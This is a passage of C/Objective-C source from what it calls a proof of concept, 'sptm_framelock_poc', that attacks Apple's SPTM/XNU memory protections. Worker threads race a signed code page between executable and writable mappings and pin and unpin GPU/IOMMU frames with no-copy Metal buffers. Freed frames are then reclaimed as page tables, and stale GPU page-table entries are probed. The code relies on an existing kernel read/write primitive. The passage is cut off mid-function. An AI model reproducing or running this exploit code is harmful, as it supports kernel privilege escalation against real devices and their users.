        if (rc == 0 && pid > 0) {
            gFL_HelperPids[idx] = pid;
            gFL_NHelpers++;
        } else {
            errno = rc ? rc : EPERM;
            break;
        }
    }
    if (gFL_NHelpers == 0) {
        int e = errno;
        munmap(sh, sizeof(*sh));
        gFL_HelperShared = NULL;
        errno = e;
        return -25;
    }
    return 0;
}

int sptm_framelock_poc_helper_child(const char *shm_path, int index)
{
    if (!shm_path || index < 0 || index >= 4) return 2;
    int fd = open(shm_path, O_RDWR);
    if (fd < 0) return 3;
    void *mem = mmap(NULL, sizeof(struct fl_helper_shared),
                     PROT_READ | PROT_WRITE, MAP_SHARED, fd, 0);
    close(fd);
    if (mem == MAP_FAILED) return 4;
    gFL_HelperShared = (struct fl_helper_shared *)mem;
    fl_helper_child_main(index);
    return 0;
}

void sptm_framelock_poc_cleanup_helpers(void)
{
    if (gFL_HelperShared) {
        atomic_store_explicit(&gFL_HelperShared->stop, 1, memory_order_release);
    }
    for (int i = 0; i < gFL_NHelpers; i++) {
        if (gFL_HelperPids[i] > 0) {
            int st = 0;
            while (waitpid(gFL_HelperPids[i], &st, 0) < 0 && errno == EINTR) {}
            gFL_HelperPids[i] = -1;
        }
    }
    if (gFL_HelperShared) {
        munmap(gFL_HelperShared, sizeof(*gFL_HelperShared));
        gFL_HelperShared = NULL;
    }
    if (gFL_HelperPath[0]) {
        unlink(gFL_HelperPath);
        gFL_HelperPath[0] = 0;
    }
    gFL_NHelpers = 0;
}

struct file_ctx {
    unsigned seed;
    int index;
    int fd;
    struct fl_barrier *barrier;
};

static void *file_retype_worker(void *arg)
{
    struct file_ctx *ctx = (struct file_ctx *)arg;
    if (!atomic_load_explicit(&gFL_SignedFileReady, memory_order_acquire) ||
        ctx->fd < 0) {
        while (!atomic_load_explicit(&gFL_Stop, memory_order_relaxed)) {
            fl_sleep_ms(1);
        }
        return NULL;
    }
    const size_t pg = gPageSize;
    const off_t off = gFL_SignedFileOff;
    unsigned long i = 0;

    while (!atomic_load_explicit(&gFL_Stop, memory_order_relaxed)) {
        // Both file workers start together and race the same physical signed
        // __TEXT page (same file offset/frame) through RX and writable-private
        // faults, then tear down together. Current VAs are published while the
        // mappings are held stable so the main thread can sample their PTEs.
        fl_barrier_wait(ctx->barrier);
        if (atomic_load_explicit(&gFL_Stop, memory_order_relaxed)) break;

        // Executable mapping of a signed __TEXT page: faulting it enters the
        // frame as XNU_USER_EXEC.
        uint8_t *rx = mmap(NULL, pg, PROT_READ | PROT_EXEC,
                           MAP_PRIVATE, ctx->fd, off);
        int rxErr = (rx == MAP_FAILED) ? errno : 0;
        // Writable private mapping of the same file page. A read fault keeps
        // the same physical vnode page (no COW) while asking pmap for a
        // writable mapping, which can retype the frame to XNU_DEFAULT.
        uint8_t *rw = mmap(NULL, pg, PROT_READ | PROT_WRITE,
                           MAP_PRIVATE, ctx->fd, off);
        int rwErr = (rw == MAP_FAILED) ? errno : 0;
        if ((rx == MAP_FAILED || rw == MAP_FAILED) &&
            atomic_exchange_explicit(&gFL_FileMapErrLogged, 1,
                                     memory_order_relaxed) == 0) {
            fl_log("file worker mmap failed idx=%d rx=%p(errno=%d) "
                   "rw=%p(errno=%d) fd=%d off=0x%llx",
                   ctx->index, rx, rxErr, rw, rwErr,
                   ctx->fd, (unsigned long long)off);
        }

        if (rx != MAP_FAILED) {
            volatile uint8_t v = rx[0];
            (void)v;
        }
        if (rw != MAP_FAILED) {
            volatile uint8_t v = rw[pg / 2];
            (void)v;
        }

        // Consistency oracle on the retyped signed frame: RX and RW private
        // mappings of an unmodified file page must read identical contents.
        if (rx != MAP_FAILED && rw != MAP_FAILED) {
            fl_barrier();
            uint64_t a = *(volatile uint64_t *)(rx + 0x100);
            uint64_t b = *(volatile uint64_t *)(rw + 0x100);
            if (a != b) {
                fl_barrier();
                uint64_t a2 = *(volatile uint64_t *)(rx + 0x100);
                uint64_t b2 = *(volatile uint64_t *)(rw + 0x100);
                if (a2 == a && b2 == b && a != b && i > 1) {
                    atomic_fetch_add_explicit(&gFL_Anomalies, 1,
                                              memory_order_relaxed);
                    fl_log("signed frame mismatch rx=0x%llx rw=0x%llx iter=%lu",
                           (unsigned long long)a, (unsigned long long)b, i);
                }
            }
        }

        if (rx != MAP_FAILED && rw != MAP_FAILED) {
            atomic_fetch_add_explicit(&gFL_FileGen[ctx->index], 1,
                                      memory_order_relaxed);
            atomic_store_explicit(&gFL_FileRxVa[ctx->index],
                                  (uintptr_t)rx, memory_order_relaxed);
            atomic_store_explicit(&gFL_FileRwVa[ctx->index],
                                  (uintptr_t)rw, memory_order_relaxed);
            atomic_store_explicit(&gFL_FileStable[ctx->index], 1,
                                  memory_order_release);
            // Hold both maps stable briefly so the 100 ms KRW PTE sampler
            // reliably observes the RX/RW mappings while they are live.
            usleep(1000);
        }

        fl_barrier_wait(ctx->barrier);
        atomic_store_explicit(&gFL_FileStable[ctx->index], 0,
                              memory_order_release);
        atomic_store_explicit(&gFL_FileRxVa[ctx->index], 0,
                              memory_order_relaxed);
        atomic_store_explicit(&gFL_FileRwVa[ctx->index], 0,
                              memory_order_relaxed);
        if (rw != MAP_FAILED) munmap(rw, pg);
        if (rx != MAP_FAILED) munmap(rx, pg);
        if (atomic_load_explicit(&gFL_Stop, memory_order_relaxed)) break;
        fl_bump(2);
        i++;
    }
    return NULL;
}

// ---------------------------------------------------------------------------
// Worker 4: GPU/IOMMU resource lifecycle churn + immediate twig reclaim
// ---------------------------------------------------------------------------

struct gpu_ctx {
    int index;
    size_t reclaimOffset;
};

static void *gpu_churn_worker(void *arg)
{
    struct gpu_ctx *ctx = (struct gpu_ctx *)arg;
    id<MTLDevice> device = gMTLDevice;
    if (!device) {
        while (!atomic_load_explicit(&gFL_Stop, memory_order_relaxed)) {
            fl_sleep_ms(1);
        }
        return NULL;
    }

    id<MTLCommandQueue> queue = [device newCommandQueue];
    MTLTextureDescriptor *dstDesc =
        [MTLTextureDescriptor texture2DDescriptorWithPixelFormat:MTLPixelFormatBGRA8Unorm
                                                           width:256
                                                          height:256
                                                       mipmapped:NO];
    dstDesc.usage = MTLTextureUsageShaderRead | MTLTextureUsageShaderWrite;
    dstDesc.storageMode = MTLStorageModeShared;
    id<MTLTexture> dst = [device newTextureWithDescriptor:dstDesc];

    NSArray<NSNumber *> *widths = @[ @64, @128, @192, @256 ];
    NSMutableArray<NSDictionary *> *propDicts =
        [NSMutableArray arrayWithCapacity:widths.count];
    for (NSNumber *wn in widths) {
        unsigned w = wn.unsignedIntValue;
        [propDicts addObject:@{
            (NSString *)kIOSurfaceWidth: @(w),
            (NSString *)kIOSurfaceHeight: @(w),
            (NSString *)kIOSurfaceBytesPerRow: @(w * 4u),
            (NSString *)kIOSurfaceBytesPerElement: @4,
            (NSString *)kIOSurfacePixelFormat: @0x42475241,
            (NSString *)kIOSurfaceAllocSize: @(w * w * 4u),
        }];
    }

    NSMutableArray<id<MTLCommandBuffer>> *inFlight =
        [NSMutableArray arrayWithCapacity:16];

    unsigned long i = 0;
    while (!atomic_load_explicit(&gFL_Stop, memory_order_relaxed)) {
        @autoreleasepool {
            NSUInteger vi = (NSUInteger)(i & 3u);
            unsigned w = widths[vi].unsignedIntValue;
            NSDictionary *props = propDicts[vi];

            IOSurfaceRef surf =
                IOSurfaceCreate((__bridge CFDictionaryRef)props);
            if (surf) {
                IOSurfaceLock(surf, 0, NULL);
                void *base = IOSurfaceGetBaseAddress(surf);
                if (base) {
                    size_t surfaceBytes = (size_t)w * (size_t)w * 4u;
                    volatile uint8_t *vp = (volatile uint8_t *)base;
                    for (size_t off = 0; off < surfaceBytes; off += gPageSize)
                        vp[off] = (uint8_t)((i + (unsigned long)ctx->index) & 0xFF);
                    if (surfaceBytes > 0)
                        vp[surfaceBytes - 1] = (uint8_t)(i ^ 0x5A);
                }
                IOSurfaceUnlock(surf, 0, NULL);

                MTLTextureDescriptor *srcDesc =
                    [MTLTextureDescriptor
                        texture2DDescriptorWithPixelFormat:MTLPixelFormatBGRA8Unorm
                                                     width:w
                                                    height:w
                                                 mipmapped:NO];
                srcDesc.usage = MTLTextureUsageShaderRead;
                srcDesc.storageMode = MTLStorageModeShared;
                id<MTLTexture> src =
                    [device newTextureWithDescriptor:srcDesc
                                           iosurface:surf
                                               plane:0];
                CFRelease(surf);

                if (src) {
                    id<MTLCommandBuffer> cb = [queue commandBuffer];
                    id<MTLBlitCommandEncoder> blit = [cb blitCommandEncoder];
                    if (blit) {
                        [blit copyFromTexture:src
                                 sourceSlice:0
                                 sourceLevel:0
                                sourceOrigin:MTLOriginMake(0, 0, 0)
                                  sourceSize:MTLSizeMake(w, w, 1)
                                   toTexture:dst
                            destinationSlice:0
                            destinationLevel:0
                          destinationOrigin:MTLOriginMake(0, 0, 0)];
                        [blit endEncoding];
                    }
                    [cb commit];

                    // Keep up to 16 command buffers in flight. src/surface
                    // locals die when this autorelease pool drains, while the
                    // command buffer may still be running on the GPU.
                    if (inFlight.count >= 16) {
                        id<MTLCommandBuffer> old = inFlight.firstObject;
                        if (old.status != MTLCommandBufferStatusCompleted)
                            [old waitUntilCompleted];
                        [inFlight removeObjectAtIndex:0];
                    }
                    [inFlight addObject:cb];
                }
            }
        }

        // Immediately churn this worker's dedicated twig right after the GPU
        // resources were released: allocate a fresh leaf table and data page,
        // then free them, so recently unpinned IOSurface frames can be reused
        // as XNU_PAGE_TABLE / data frames while UAT unpin is in flight.
        if (gPTBase && gPageSize) {
            uint8_t *slot = gPTBase + ctx->reclaimOffset;
            uint8_t *p = mmap(slot, gPageSize, PROT_READ | PROT_WRITE,
                              MAP_FIXED | MAP_PRIVATE | MAP_ANON, -1, 0);
            if (p != MAP_FAILED) {
                p[0] = (uint8_t)(i + (unsigned long)ctx->index);
                (void)mprotect(p, gPageSize, PROT_READ);
            }
            (void)mmap(slot, gPageSize, PROT_NONE,
                       MAP_FIXED | MAP_PRIVATE | MAP_ANON, -1, 0);
        }

        fl_bump(3);
        i++;
    }

    for (id<MTLCommandBuffer> cb in inFlight) {
        if (cb.status != MTLCommandBufferStatusCompleted)
            [cb waitUntilCompleted];
    }
    [inFlight removeAllObjects];
    return NULL;
}

// ---------------------------------------------------------------------------
// Worker 5: controlled no-copy MTLBuffer pin/unpin -> immediate twig reclaim
//
// Each iteration maps a page from a fixed GPU slot arena, hands that exact
// page to Metal via newBufferWithBytesNoCopy, blits into it, and releases it.
// When the command buffer completes and the buffer is deallocated, the
// deallocator drops the slot mapping (freeing the known frame) and immediately
// faults a page in the worker's dedicated 32 MiB twig so the freshly frozen
// physical frame is targeted for page-table/data-frame reuse right after UAT
// unpin. Ring size 4 < 8 slots per worker guarantees a slot's previous buffer
// deallocator has run before the slot is reused.
// ---------------------------------------------------------------------------

#if SPTM_FL_HAVE_TERMINUS
static bool fl_krw_telemetry_active(void);
static bool fl_krw_fte_read(uint64_t pa, uint8_t *type, uint8_t *flags,
                            uint32_t *lock);
static bool fl_krw_fte_raw(uint64_t pa, uint64_t *lo, uint64_t *hi);
static bool fl_krw_probe_page_pa(uint64_t va, uint64_t *dataPa,
                                 uint64_t *leafPa);
static void fl_krw_record_reclaim_probe(int worker, int slot,
                                        bool haveSlot, uint64_t slotPa,
                                        bool haveTwig, uint64_t twigLeafPa,
                                        uint64_t twigDataPa);
#endif

static void fl_nocopy_reclaim(int worker, int slot)
{
    const unsigned long seq =
        atomic_fetch_add_explicit(&gFL_NoCopyReclaims, 1,
                                  memory_order_relaxed) + 1;
    const bool sample = ((seq & 1023UL) == 0);
    uint64_t slotPa = 0, slotLeafPa = 0;
    bool haveSlotPa = false;
    uint8_t *twigSlot = NULL;
    size_t twigPg = gPageSize;
#if SPTM_FL_HAVE_TERMINUS
    if (sample && gFL_GPUArena && gPageSize && fl_krw_telemetry_active()) {
        uint8_t *slotVaPre = gFL_GPUArena + (size_t)slot * gPageSize;
        haveSlotPa = fl_krw_probe_page_pa((uint64_t)slotVaPre,
                                          &slotPa, &slotLeafPa);
    }
#endif
    const size_t pg = gPageSize;
    if (gFL_GPUArena && pg) {
        uint8_t *slotVa = gFL_GPUArena + (size_t)slot * pg;
        (void)mmap(slotVa, pg, PROT_NONE,
                   MAP_FIXED | MAP_PRIVATE | MAP_ANON, -1, 0);
    }
    if (gPTBase && gTwigSpan) {
        while (atomic_exchange_explicit(&gFL_GPUReclaimLock[worker], 1,
                                        memory_order_acquire)) {
            fl_cpu_relax();
        }
        twigSlot = gPTBase + (size_t)(4 + worker) * gTwigSpan;
        twigPg = pg;
        uint8_t *p = mmap(twigSlot, twigPg, PROT_READ | PROT_WRITE,
                          MAP_FIXED | MAP_PRIVATE | MAP_ANON, -1, 0);
        if (p != MAP_FAILED) {
            p[0] = 0x5A;
            p[twigPg - 1] = 0xA5;
        }
#if SPTM_FL_HAVE_TERMINUS
        if (sample && p != MAP_FAILED && fl_krw_telemetry_active()) {
            uint64_t twigDataPa = 0, twigLeafPa = 0;
            bool haveTwig = fl_krw_probe_page_pa((uint64_t)twigSlot,
                                                 &twigDataPa, &twigLeafPa);
            fl_krw_record_reclaim_probe(worker, slot,
                                        haveSlotPa, slotPa,
                                        haveTwig, twigLeafPa, twigDataPa);
        }
#else
        (void)sample;
        (void)haveSlotPa;
        (void)slotPa;
        (void)slotLeafPa;
        (void)twigSlot;
        (void)twigPg;
#endif
        (void)mmap(twigSlot, twigPg, PROT_NONE,
                   MAP_FIXED | MAP_PRIVATE | MAP_ANON, -1, 0);
        atomic_store_explicit(&gFL_GPUReclaimLock[worker], 0,
                              memory_order_release);
    }
    if (gFL_GPUArena)
        atomic_store_explicit(&gFL_GPUSlotBusy[slot], 0,
                              memory_order_release);
}

struct nocopy_ctx {
    int index;
};

static void *nocopy_gpu_worker(void *arg)
{
    struct nocopy_ctx *ctx = (struct nocopy_ctx *)arg;
    id<MTLDevice> device = gMTLDevice;
    if (!device || !gFL_GPUArena) {
        while (!atomic_load_explicit(&gFL_Stop, memory_order_relaxed)) {
            fl_sleep_ms(1);
        }
        return NULL;
    }

    id<MTLCommandQueue> queue = [device newCommandQueue];
    MTLTextureDescriptor *srcDesc =
        [MTLTextureDescriptor texture2DDescriptorWithPixelFormat:MTLPixelFormatBGRA8Unorm
                                                           width:64
                                                          height:64
                                                       mipmapped:NO];
    srcDesc.usage = MTLTextureUsageShaderRead;
    srcDesc.storageMode = MTLStorageModeShared;
    id<MTLTexture> srcTex = [device newTextureWithDescriptor:srcDesc];

    NSMutableArray<id<MTLCommandBuffer>> *ring =
        [NSMutableArray arrayWithCapacity:4];
    const int worker = ctx->index;
    const NSUInteger pg = gPageSize;
    unsigned long i = 0;

    while (!atomic_load_explicit(&gFL_Stop, memory_order_relaxed)) {
        @autoreleasepool {
            if (ring.count >= 4) {
                id<MTLCommandBuffer> old = ring.firstObject;
                if (old.status != MTLCommandBufferStatusCompleted)
                    [old waitUntilCompleted];
                [ring removeObjectAtIndex:0];
                old = nil; // release command buffer -> triggers buffer deallocator
            }

            int slot = worker * 8 + (int)(i & 7u);
            uint32_t spins = 0;
            while (atomic_load_explicit(&gFL_GPUSlotBusy[slot],
                                        memory_order_acquire) &&
                   !atomic_load_explicit(&gFL_Stop, memory_order_relaxed)) {
                fl_cpu_relax();
                if ((++spins & 0xFFFFu) == 0) usleep(50);
            }
            if (atomic_load_explicit(&gFL_Stop, memory_order_relaxed)) break;

            uint8_t *slotVa = gFL_GPUArena + (size_t)slot * pg;
            uint8_t *p = mmap(slotVa, pg, PROT_READ | PROT_WRITE,
                              MAP_FIXED | MAP_PRIVATE | MAP_ANON, -1, 0);
            if (p == MAP_FAILED) {
                if (atomic_exchange_explicit(&gFL_NoCopyErrLogged, 1,
                                             memory_order_relaxed) == 0) {
                    fl_log("nocopy worker: slot mmap failed errno=%d", errno);
                }
                continue;
            }
            p[0] = 0x33;
            p[pg - 1] = 0xCC;
            atomic_store_explicit(&gFL_GPUSlotBusy[slot], 1,
                                  memory_order_release);

            id<MTLBuffer> buf =
                [device newBufferWithBytesNoCopy:slotVa
                                          length:pg
                                         options:MTLResourceStorageModeShared
                                     deallocator:^(void *pointer,
                                                   NSUInteger length) {
                (void)pointer;
                (void)length;
                fl_nocopy_reclaim(worker, slot);
            }];
            if (!buf) {
                if (atomic_exchange_explicit(&gFL_NoCopyErrLogged, 2,
                                             memory_order_relaxed) == 0) {
                    fl_log("nocopy worker: newBufferWithBytesNoCopy returned nil");
                }
                (void)mmap(slotVa, pg, PROT_NONE,
                           MAP_FIXED | MAP_PRIVATE | MAP_ANON, -1, 0);
                atomic_store_explicit(&gFL_GPUSlotBusy[slot], 0,
                                      memory_order_release);
                continue;
            }

            id<MTLCommandBuffer> cb = [queue commandBuffer];
            id<MTLBlitCommandEncoder> blit = [cb blitCommandEncoder];
            if (blit) {
                [blit copyFromTexture:srcTex
                         sourceSlice:0
                         sourceLevel:0
                        sourceOrigin:MTLOriginMake(0, 0, 0)
                          sourceSize:MTLSizeMake(64, 64, 1)
                            toBuffer:buf
                   destinationOffset:0
              destinationBytesPerRow:256
            destinationBytesPerImage:pg];
                [blit endEncoding];
            }
            [cb commit];
            [ring addObject:cb];
            atomic_fetch_add_explicit(&gFL_NoCopyIters, 1,
                                      memory_order_relaxed);
        }
        i++;
    }

    for (id<MTLCommandBuffer> cb in ring) {
        if (cb.status != MTLCommandBufferStatusCompleted)
            [cb waitUntilCompleted];
    }
    [ring removeAllObjects];
    return NULL;
}

// ---------------------------------------------------------------------------
// Worker 6: no-copy MTLBuffer pin/unpin on the SAME signed __TEXT frame
//
// Each iteration maps the signed __TEXT page (same fd/file offset used by the
// RX/RW retype workers), faults it, wraps that mapping in a no-copy MTLBuffer,
// and blits FROM the buffer into a texture. Metal therefore pins the exact
// physical file frame through UAT while the file workers concurrently retype
// that same frame between XNU_USER_EXEC and XNU_DEFAULT. The buffer deallocator
// unmaps our private mapping after the GPU completes.
// ---------------------------------------------------------------------------

struct filegpu_ctx {
    int index;
};

static void *filegpu_worker(void *arg)
{
    (void)arg;
    id<MTLDevice> device = gMTLDevice;
    if (!device || gFL_SignedFileFd < 0 || !gPageSize) {
        while (!atomic_load_explicit(&gFL_Stop, memory_order_relaxed)) {
            fl_sleep_ms(1);
        }
        return NULL;
    }

    id<MTLCommandQueue> queue = [device newCommandQueue];
    MTLTextureDescriptor *dstDesc =
        [MTLTextureDescriptor
            texture2DDescriptorWithPixelFormat:MTLPixelFormatBGRA8Unorm
                                         width:64
                                        height:64
                                     mipmapped:NO];
    dstDesc.usage = MTLTextureUsageShaderRead | MTLTextureUsageShaderWrite;
    dstDesc.storageMode = MTLStorageModeShared;
    id<MTLTexture> dst = [device newTextureWithDescriptor:dstDesc];

    NSMutableArray<id<MTLCommandBuffer>> *ring =
        [NSMutableArray arrayWithCapacity:8];
    const size_t pg = gPageSize;
    const off_t off = gFL_SignedFileOff;
    const int fd = gFL_SignedFileFd;

    while (!atomic_load_explicit(&gFL_Stop, memory_order_relaxed)) {
        @autoreleasepool {
            if (ring.count >= 8) {
                id<MTLCommandBuffer> old = ring.firstObject;
                if (old.status != MTLCommandBufferStatusCompleted)
                    [old waitUntilCompleted];
                [ring removeObjectAtIndex:0];
                old = nil;
            }

            uint8_t *p = mmap(NULL, pg, PROT_READ | PROT_WRITE,
                              MAP_PRIVATE, fd, off);
            if (p == MAP_FAILED) {
                if (atomic_exchange_explicit(&gFL_FileGpuErrLogged, 1,
                                             memory_order_relaxed) == 0) {
                    fl_log("filegpu worker: mmap failed errno=%d", errno);
                }
                usleep(1000);
                continue;
            }
            volatile uint8_t v = p[0];
            (void)v;

            id<MTLBuffer> buf =
                [device newBufferWithBytesNoCopy:p
                                          length:pg
                                         options:MTLResourceStorageModeShared
                                     deallocator:^(void *pointer,
                                                   NSUInteger length) {
                (void)munmap(pointer, (size_t)length);
            }];
            if (!buf) {
                if (atomic_exchange_explicit(&gFL_FileGpuErrLogged, 2,
                                             memory_order_relaxed) == 0) {
                    fl_log("filegpu worker: newBufferWithBytesNoCopy(signed page) returned nil");
                }
                munmap(p, pg);
                usleep(1000);
                continue;
            }

            id<MTLCommandBuffer> cb = [queue commandBuffer];
            id<MTLBlitCommandEncoder> blit = [cb blitCommandEncoder];
            if (blit) {
                [blit copyFromBuffer:buf
                        sourceOffset:0
                   sourceBytesPerRow:256
                 sourceBytesPerImage:pg
                          sourceSize:MTLSizeMake(64, 64, 1)
                           toTexture:dst
                    destinationSlice:0
                    destinationLevel:0
                   destinationOrigin:MTLOriginMake(0, 0, 0)];
                [blit endEncoding];
            }
            [cb commit];
            [ring addObject:cb];
            atomic_fetch_add_explicit(&gFL_FileGpuIters, 1,
                                      memory_order_relaxed);
        }
    }

    for (id<MTLCommandBuffer> cb in ring) {
        if (cb.status != MTLCommandBufferStatusCompleted)
            [cb waitUntilCompleted];
    }
    [ring removeAllObjects];
    return NULL;
}

// ---------------------------------------------------------------------------
// Worker 7: XNU_USER_DEBUG <-> XNU_DEFAULT same-frame race
//
// A shared read/write mapping of a non-code-signed temp file has its vm_map
// entry's vme_xnu_user_debug bit set via KRW. Faulting a page enters frame
// type XNU_USER_DEBUG (0x0f). pwrite()ing the same bytes to the backing file
// dirties the vnode page and triggers pmap_disconnect_options(RETYPE) back
// to XNU_DEFAULT (0x0b), racing the next fault on the exact same frame.
// ---------------------------------------------------------------------------

static void fl_debug_sigbus_handler(int sig, siginfo_t *info, void *ucontext)
{
    (void)ucontext;
    sigjmp_buf *jb = fl_get_debug_jmp();
    if (jb) {
        atomic_store_explicit(&gFL_LastSignum, sig, memory_order_relaxed);
        if (info) {
            atomic_store_explicit(&gFL_LastSigcode, info->si_code,
                                  memory_order_relaxed);
            atomic_store_explicit(&gFL_LastSigaddr,
                                  (uintptr_t)info->si_addr,
                                  memory_order_relaxed);
        }
        fl_set_debug_jmp(NULL);
        atomic_fetch_add_explicit(&gFL_DebugSignalHits, 1,
                                  memory_order_relaxed);
        siglongjmp(*jb, 1);
    }
    // Never let a stray SIGBUS/SIGSEGV kill the process while the socket
    // carrier is still active: park just the faulting thread.
    atomic_fetch_add_explicit(&gFL_DebugSignalHits, 1, memory_order_relaxed);
    if (gFL_RawMsgFd >= 0) FL_RAW_MSG("SIG_PARK\n");
    for (;;) __asm__ volatile("yield");
}

static void fl_install_sigbus_recovery(void)
{
    struct sigaction sa;
    memset(&sa, 0, sizeof(sa));
    sa.sa_sigaction = fl_debug_sigbus_handler;
    sa.sa_flags = SA_SIGINFO | SA_NODEFER;
    sigemptyset(&sa.sa_mask);
    sigaction(SIGBUS, &sa, NULL);
    sigaction(SIGSEGV, &sa, NULL);
}

static bool fl_safe_probe_byte(uint8_t *p, uint8_t *out)
{
    if (!p) return false;
    sigjmp_buf jb;
    if (sigsetjmp(jb, 1) == 0) {
        fl_set_debug_jmp(&jb);
        __asm__ volatile("" ::: "memory");
        volatile uint8_t v = p[0];
        if (out) *out = v;
        fl_set_debug_jmp(NULL);
        return true;
    }
    return false;
}

static void *debug_fault_worker(void *arg)
{
    (void)arg;
    const size_t pg = gPageSize;
    while (!atomic_load_explicit(&gFL_Stop, memory_order_relaxed)) {
        if (!gFL_DebugMap || !gFL_DebugSize) {
            fl_sleep_ms(1);
            continue;
        }
        sigjmp_buf jb;
        int savedErrno = errno;
        if (sigsetjmp(jb, 1) == 0) {
            fl_set_debug_jmp(&jb);
            __asm__ volatile("" ::: "memory");
            for (size_t off = 0; off < gFL_DebugSize; off += pg) {
                volatile uint8_t v = gFL_DebugMap[off];
                (void)v;
            }
            fl_set_debug_jmp(NULL);
            atomic_fetch_add_explicit(&gFL_DebugFaultIters, 1,
                                      memory_order_relaxed);
        } else {
            // Recovered from KERN_PROTECTION_FAILURE: XNU's
            // vm_fault_pmap_validate_page rejects a debug/exec mapping while
            // the vnode page is cleaning/IOPL-wired (concurrent pwrite()).
            // That is a VM guard, not an SPTM violation; retry.
        }
        errno = savedErrno;
    }
    return NULL;
}

static void *debug_pwrite_worker(void *arg)
{
    (void)arg;
    while (!atomic_load_explicit(&gFL_Stop, memory_order_relaxed)) {
        if (gFL_DebugFd < 0 || !gFL_DebugBuf || !gFL_DebugSize) {
            fl_sleep_ms(1);
            continue;
        }
        if (atomic_load_explicit(&gFL_DebugPhase,
                                 memory_order_acquire) != 1) {
            usleep(50);
            continue;
        }
        ssize_t w = pwrite(gFL_DebugFd, gFL_DebugBuf, gFL_DebugSize, 0);
        if (w < 0 && errno == EINTR) continue;
        atomic_fetch_add_explicit(&gFL_DebugPwriteIters, 1,
                                  memory_order_relaxed);
    }
    return NULL;
}

static void *debug_gpu_worker(void *arg)
{
    (void)arg;
    id<MTLDevice> device = gMTLDevice;
    const size_t pg = gPageSize;
    const uint32_t magic = 0xA1B2C3D4u;
    int errLogged = 0;
    while (!atomic_load_explicit(&gFL_Stop, memory_order_relaxed)) {
        if (!device || !gFLGMMU || !pg) {
            usleep(1000);
            continue;
        }
        @autoreleasepool {
            uint8_t *anon = mmap(NULL, pg, PROT_READ | PROT_WRITE,
                                 MAP_PRIVATE | MAP_ANON, -1, 0);
            if (anon == MAP_FAILED) {
                if (!errLogged) {
                    errLogged = 1;
                    fl_log("v36 victim: anon mmap failed errno=%d", errno);
                }
                usleep(1000);
                continue;
            }
            uint32_t *wp = (uint32_t *)anon;
            size_t words = pg / sizeof(uint32_t);
            for (size_t i = 0; i < words; i++) wp[i] = magic ^ (uint32_t)i;
            __asm__ volatile("" ::: "memory");

            unsigned long before = atomic_load_explicit(&gFL_GpuDeallocs,
                                                        memory_order_relaxed);
            id<MTLBuffer> victim =
                [device newBufferWithBytesNoCopy:anon
                                          length:pg
                                         options:MTLResourceStorageModeShared
                                     deallocator:^(void *pointer,
                                                   NSUInteger length) {
                (void)pointer;
                (void)length;
                atomic_fetch_add_explicit(&gFL_GpuDeallocs, 1,
                                          memory_order_relaxed);
            }];
            if (!victim) {
                if (!errLogged) {
                    errLogged = 1;
                    fl_log("v36 victim: newBufferWithBytesNoCopy(nil)");
                }
                munmap(anon, pg);
                usleep(1000);
                continue;
            }
            NSError *err = nil;
            BOOL ok = [gFLGMMU legacyCopyFrom:victim
                                         words:words
                                         error:&err];
            uint32_t got = 0;
            if (gFLGMMU.scratch)
                got = *(uint32_t *)gFLGMMU.scratch.contents;
            if (!ok || got != magic) {
                if (!errLogged) {
                    errLogged = 1;
                    fl_log("v36 victim prime failed ok=%d got=0x%08x exp=0x%08x err=%s",
                           ok ? 1 : 0, got, magic,
                           err ? err.localizedDescription.UTF8String : "?");
                }
            }
            uint64_t va = (uint64_t)victim.gpuAddress;
            atomic_store_explicit(&gFL_DebugMagic, magic,
                                  memory_order_relaxed);
            victim = nil;
            // Wait for the no-copy MTLBuffer deallocation/IOMMU unregister
            // before dropping the CPU mapping and returning the page to VM.
            for (int i = 0; i < 200; i++) {
                if (atomic_load_explicit(&gFL_GpuDeallocs,
                                         memory_order_relaxed) != before)
                    break;
                usleep(50);
            }
            munmap(anon, pg);
            atomic_fetch_add_explicit(&gFL_DebugGpuIters, 1,
                                      memory_order_relaxed);
            atomic_store_explicit(&gFL_DebugRawVA, va,
                                  memory_order_release);
            atomic_fetch_add_explicit(&gFL_DebugPhaseCycles, 1,
                                      memory_order_relaxed);
            usleep(8000);
            atomic_store_explicit(&gFL_DebugRawVA, 0,
                                  memory_order_release);
        }
    }
    return NULL;
}

static void *debug_raw_worker(void *arg)
{
    (void)arg;
    while (!atomic_load_explicit(&gFL_Stop, memory_order_relaxed)) {
        uint64_t va = atomic_load_explicit(&gFL_DebugRawVA,
                                           memory_order_acquire);
        if (va && gFLGMMU) {
            @autoreleasepool {
                uint32_t v = 0;
                NSString *why = nil;
                BOOL ok = [gFLGMMU rawReadAtAddress:va
                                              value:&v
                                        errorString:&why];
                if (ok) {
                    unsigned long n = atomic_fetch_add_explicit(
                        &gFL_RawProbes, 1, memory_order_relaxed) + 1;
                    uint32_t magic = atomic_load_explicit(&gFL_DebugMagic,
                                                          memory_order_relaxed);
                    if (v == magic) {
                        atomic_fetch_add_explicit(&gFL_RawMagic, 1,
                                                  memory_order_relaxed);
                    } else if (v == 0) {
                        atomic_fetch_add_explicit(&gFL_RawZero, 1,
                                                  memory_order_relaxed);
                    } else {
                        unsigned long o = atomic_fetch_add_explicit(
                            &gFL_RawOther, 1, memory_order_relaxed) + 1;
                        atomic_fetch_add_explicit(&gFL_RawStale, 1,
                                                  memory_order_relaxed);
                        if (o <= 32) {
                            fl_log("raw GPU PTE/OTHER va=0x%llx val=0x%08x "
                                   "magic=0x%08x probe#=%lu other#=%lu",
                                   (unsigned long long)va, v, magic, n, o);
                        }
                    }
                } else if (atomic_exchange_explicit(&gFL_RawErrLogged, 1,
                                                     memory_order_relaxed) == 0) {
                    fl_log("raw GPU probe error: %s",
                           why ? why.UTF8String : "?");
                }
            }
        }
        usleep(50);
    }
    return NULL;
}

// ---------------------------------------------------------------------------
// v37: explicit detachBacking + same-thread reclaim + MTL4 raw-address probe
// ---------------------------------------------------------------------------

static bool fl_stale_is_rec_marker(uint32_t v)
{
    return (v & FL_STALE_REC_MASK) == FL_STALE_REC_BASE;
}

static bool fl_stale_is_pte_word(uint32_t v, uint32_t magic)
{
    if (v == 0 || v == magic) return false;
    if (v == FL_STALE_DATA_MARKER || fl_stale_is_rec_marker(v)) return false;
    // Valid arm64 leaf descriptor: bits[1:0] == 3 and AF bit10 set.
    return ((v & 0x3u) == 0x3u) && ((v & 0x400u) != 0u);
}

static void fl_stale_set_first(_Atomic uint64_t *slot, uint64_t age_us)
{
    uint64_t expected = UINT64_MAX;
    atomic_compare_exchange_strong_explicit(slot, &expected, age_us,
                                            memory_order_relaxed,
                                            memory_order_relaxed);
}

static void fl_stale_scan_words(const uint32_t *w, unsigned n, int *category,
